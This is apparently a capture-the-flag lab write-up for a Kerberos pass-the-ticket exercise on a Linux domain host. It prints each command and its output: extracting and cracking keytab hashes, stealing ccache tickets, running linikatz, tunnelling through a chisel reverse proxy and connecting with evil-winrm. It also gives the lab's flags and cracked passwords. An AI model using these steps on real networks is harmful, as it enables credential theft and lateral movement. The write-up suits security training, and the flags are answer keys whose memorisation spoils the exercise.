### Pass The Ticket Linux Exercise
 
IP: 10.129.204.23 (LINUX01)
 
---
 
### Question 1:
Connect to the target machine using SSH to the port TCP/2222 and the provided credentials. Read the flag in David's home directory.
 
I start off by SSH'ing to the target with the given password and user.
 
```diff
+ $ ssh david@inlanefreight.htb@10.129.204.23 -p 2222
+ david@inlanefreight.htb@linux01:~$ cat flag.txt
```
 
	Gett1ng_Acc3$$_to_LINUX01
 
&#x1F6A9; found **Gett1ng_Acc3$$_to_LINUX01**.
 
---
 
### Question 2:
Which group can connect to LINUX01?
 
Next I take a look at the users that can connect to LINUX01.
 
```diff
+ david@inlanefreight.htb@linux01:~$ realm list
```
 
	permitted-logins: david@inlanefreight.htb, julio@inlanefreight.htb
	permitted-groups: Linux Admins
 
&#x1F6A9; found **Linux Admins**.
 
---
 
### Question 3:
Look for a keytab file that you have read and write access. Submit the file name as a response.
 
Afterwards, I begin my search for the keytab file.
 
```diff
+ david@inlanefreight.htb@linux01:~$ find / -name *keytab* -ls 2>/dev/null
```
 
	-rw-rw-rw- /opt/specialfiles/carlos.keytab
 
&#x1F6A9; found **carlos.keytab**.
 
---
 
### Question 4:
Extract the hashes from the keytab file you found, crack the password, log in as the user and submit the flag in the user's home directory.
 
I want to extract the hashes. Even though the machine provides the tool, I wanted to get it on the machine myself anyway.
 
```diff
+ $ scp -P 2222 keytabextract.py 'david@inlanefreight.htb@10.129.204.23:/tmp/'
+ david@inlanefreight.htb@linux01:~$ python3 /tmp/keytabextract.py /opt/specialfiles/carlos.keytab
```
 
	REALM : INLANEFREIGHT.HTB
	SERVICE PRINCIPAL : carlos/
	NTLM HASH : a738f92b3c08b424ec2d99589a9cce60
 
Passing this NTLM hash to crackstation.net, it reveals the plaintext password to be Password5, so I swap to the user and read the flag.
 
```diff
+ david@inlanefreight.htb@linux01:~$ su carlos@inlanefreight.htb
+ carlos@inlanefreight.htb@linux01:~$ cat flag.txt
```
 
	C@rl0s_1$_H3r3
 
&#x1F6A9; found **C@rl0s_1$_H3r3**.
 
---
 
### Question 5:
Check Carlos' crontab, and look for keytabs to which Carlos has access. Try to get the credentials of the user svc_workstations and use them to authenticate via SSH. Submit the flag.txt in svc_workstations' home directory.
 
Now I take a look at Carlos' crontab to look for any keytabs.
 
```diff
+ carlos@inlanefreight.htb@linux01:~$ crontab -l
```
 
	*/5 * * * * /home/carlos@inlanefreight.htb/.scripts/kerberos_script_test.sh
 
I see he has access to a kerberos script. Reading the script reveals the location of a keytab, which I pass to keytabextract.py.
 
```diff
+ carlos@inlanefreight.htb@linux01:~$ python3 /tmp/keytabextract.py /home/carlos@inlanefreight.htb/.scripts/svc_workstations.kt
```
 
This though only has AES-256, no NTLM, so I look for another keytab that may contain an NTLM.
 
```diff
+ carlos@inlanefreight.htb@linux01:~/.scripts$ ls -la
```
 
	-rw------- 1 carlos ... 246 Oct 23 23:35 svc_workstations._all.kt
 
```diff
+ carlos@inlanefreight.htb@linux01:~/.scripts$ python3 /tmp/keytabextract.py /home/carlos@inlanefreight.htb/.scripts/svc_workstations._all.kt
```
 
	NTLM HASH : 7247e8d4387e76996ff3f18a34316fdd
 
Passing this to crackstation reveals the password to be Password4, so I su to the user.
 
```diff
+ carlos@inlanefreight.htb@linux01:~/.scripts$ su - svc_workstations@inlanefreight.htb
svc_workstations@inlanefreight.htb@linux01:~$ cat flag.txt
```
 
	Mor3_4cce$$_m0r3_Pr1v$
 
&#x1F6A9; found **Mor3_4cce$$_m0r3_Pr1v$**.
 
---
 
### Question 6:
Check the sudo privileges of the svc_workstations user and get access as root. Submit the flag in /root/flag.txt directory as the response.
 
Next I check the sudo privileges of the user.
 
```diff
+ svc_workstations@inlanefreight.htb@linux01:~$ sudo -l
```
 
	(ALL) ALL
 
Seeing this, I simply su to root.
 
```diff
+ svc_workstations@inlanefreight.htb@linux01:~$ sudo su -
+ root@linux01:/# cat /root/flag.txt
```
 
	Ro0t_Pwn_K3yT4b
 
&#x1F6A9; found **Ro0t_Pwn_K3yT4b**.
 
---
 
### Question 7:
Check the /tmp directory and find Julio's Kerberos ticket (ccache file). Import the ticket and read the contents of julio.txt from the domain share folder \\DC01\julio.
 
Now I check /tmp for the available ccaches.
 
```diff
+ root@linux01:~# ls -la /tmp
```
 
	-rw-------  1 julio@inlanefreight.htb            domain users@inlanefreight.htb  1414 Dec  7 06:55 krb5cc_647401106_UqH2s0
 
With this, I just copy and export the ccache.
 
```diff
+ root@linux01:~# cp /tmp/krb5cc_647401106_UqH2s0 .
+ root@linux01:~# export KRB5CCNAME=/root/krb5cc_647401106_UqH2s0
```
 
And now use smb to access the domain shared folder in //dc01/julio.
 
```diff
+ root@linux01:~# smbclient -N //dc01/julio
+ smb: \> get julio.txt
+ smb: \> exit
+ root@linux01:~# cat julio.txt
```
 
	JuL1()_SH@re_fl@g
 
&#x1F6A9; found **JuL1()_SH@re_fl@g**.
 
---
 
### Question 8:
Use the LINUX01$ Kerberos ticket to read the flag found in \\DC01\linux01. Submit the contents as your response (the flag starts with Us1nG_).
 
Finally, I get Linikatz on the machine so that I can get the LINUX01$ ticket.
 
```diff
+ $ wget https://raw.githubusercontent.com/CiscoCXSecurity/linikatz/master/linikatz.sh
+ $ scp -P 2222 linikatz.sh 'david@inlanefreight.htb@10.129.204.23:/tmp/'
+ root@linux01:~# chmod +x /tmp/linikatz.sh
+ root@linux01:~# cd /tmp
+ root@linux01:/tmp# ./linikatz.sh
```
 
	I: [sss-check] SSS ticket list
	Ticket cache: FILE:/var/lib/sss/db/ccache_INLANEFREIGHT.HTB
	Default principal: LINUX01$@INLANEFREIGHT.HTB
 
With this found ccache, I do the same as before, copy and export, then access the share on SMB.
 
```diff
+ root@linux01:/tmp# cd /root/
+ root@linux01:~# cp /var/lib/sss/db/ccache_INLANEFREIGHT.HTB .
+ root@linux01:~# export KRB5CCNAME=/root/ccache_INLANEFREIGHT.HTB
+ root@linux01:~# smbclient -N //dc01/linux01
+ smb: \> get flag.txt
+ smb: \> exit
+ root@linux01:~# cat flag.txt
```
 
	Us1nG_KeyTab_Like_@_PRO
 
&#x1F6A9; found **Us1nG_KeyTab_Like_@_PRO**.
 
---
 
### Optional Exercise 1:
Transfer Julio's ccache file from LINUX01 to your attack host. Follow the example to use chisel and proxychains to connect via evil-winrm from your attack host to MS01 and DC01. Mark DONE when finished.
 
Now for the optional exercise, I follow the steps as in the section.
 
Hardcode IP addresses of the domain and the machines I want to attack.
 
```diff
+ $ cat /etc/hosts
```
 
	# Host addresses
 
	172.16.1.10 inlanefreight.htb   inlanefreight   dc01.inlanefreight.htb  dc01
	172.16.1.5  ms01.inlanefreight.htb  ms01
 
Modify the proxychains config file to use socks5 and port 1080.
 
```diff
+ $ cat /etc/proxychains.conf
```
 
	...SNIP...
 
	[ProxyList]
	socks5 127.0.0.1 1080
 
Download and execute chisel on the attack host.
 
```diff
+ $ wget https://github.com/jpillora/chisel/releases/download/v1.7.7/chisel_1.7.7_linux_amd64.gz
+ $ gzip -d chisel_1.7.7_linux_amd64.gz
+ $ mv chisel_* chisel && chmod +x ./chisel
+ $ sudo ./chisel server --reverse
```
 
Connect to MS01 via RDP and execute chisel.
 
```diff
+ $ xfreerdp /v:10.129.204.23 /u:david /d:inlanefreight.htb /p:Password2 /dynamic-resolution
+ C:\htb> c:\tools\chisel.exe client 10.10.14.33:8080 R:socks
```
 
Then on my root user, I just convert their ccache into a base64 string and copy it over onto my attack host.
 
```diff
+ root@linux01:~# base64 -w0 /tmp/krb5cc_647401106_UqH2s0 ; echo
+ $ echo '<string>' | base64 -d > julio.ccache
```
 
Before using Evil-WinRM, I make sure I have the krb5-user package and modify the config as stated in the section.
 
```diff
+ $ sudo apt-get install krb5-user -y
+ $ cat /etc/krb5.conf
```
 
	[libdefaults]
	        default_realm = INLANEFREIGHT.HTB
 
	...SNIP...
 
	[realms]
	    INLANEFREIGHT.HTB = {
	        kdc = dc01.inlanefreight.htb
	    }
 
	...SNIP...
 
And at last, I connect via Evil-WinRM from my attack host.
 
```diff
+ $ proxychains evil-winrm -i dc01 -r inlanefreight.htb
```
 
	*Evil-WinRM* PS C:\Users\julio\Documents>
 
DONE
